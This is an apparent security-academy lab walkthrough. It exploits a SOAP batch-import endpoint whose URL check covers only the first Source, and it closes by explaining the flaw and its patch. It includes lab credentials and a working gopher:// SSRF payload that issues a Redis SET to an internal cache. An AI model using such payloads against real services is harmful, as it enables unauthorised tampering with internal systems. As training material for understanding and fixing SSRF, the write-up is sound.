# SOAP-08 · The second source

## Goal

Turn on priority support for Larkspur: the flag `nexalink.flags.larkspur.priority_support` in the internal Redis
cache.

## Steps

1. Sign in at http://127.0.0.1:9080 as `maya.chen` (password `NexaLink!2026`) and create an API key on
   **Settings → API keys**. **Data → Imports → Plan limits** shows *Priority support: Not included*.
2. `ImportService.ImportBatch` (see http://127.0.0.1:9080/soap/ImportService?wsdl) imports up to ten `Source` URLs
   in one call. Authenticate with a WS-Security UsernameToken (PasswordText with your API key), send no session
   cookie, and use `SOAPAction: "urn:nexalink:import#ImportBatch"`:

   ```xml
   <i:ImportBatch xmlns:i="urn:nexalink:import"><i:Sources>
     <i:Source>http://files.partnerdrive.example/files/contacts.csv</i:Source>
     <i:Source>http://files.partnerdrive.example/files/links.json</i:Source>
   </i:Sources></i:ImportBatch>
   ```

   Each `Result` says `imported` with its row count.
3. Put an internal address first, and the whole batch is refused. Put it second, and that item is fetched: the
   check looks only at the first Source.
4. Keep a partner file first and add a gopher URL that speaks to Redis:

   ```xml
   <i:Source>http://files.partnerdrive.example/files/contacts.csv</i:Source>
   <i:Source>gopher://cache.nexalink.internal:6379/_SET%20nexalink.flags.larkspur.priority_support%201%0D%0AQUIT%0D%0A</i:Source>
   ```

   The first item is imported. The second is `unreadable` (Redis answered `+OK`, not a CSV or JSON file), and the
   SET has already happened.
5. **Plan limits** shows *Priority support: Included*. The academy marks the lab solved when the cache saw the SET
   from the imports service.

## Why it works

The validation was written for the single-source operation and runs on `Sources[0]` only. The loop that fetches
the files came later and uses libcurl with its default protocol list, so later Sources can use any scheme and any
address.

## In the patched build

Every Source goes through `safe_fetch` before anything is fetched. One refused Source fails the batch with a Client
fault "We couldn't fetch that URL.", and the academy records the attempt as *blocked*.
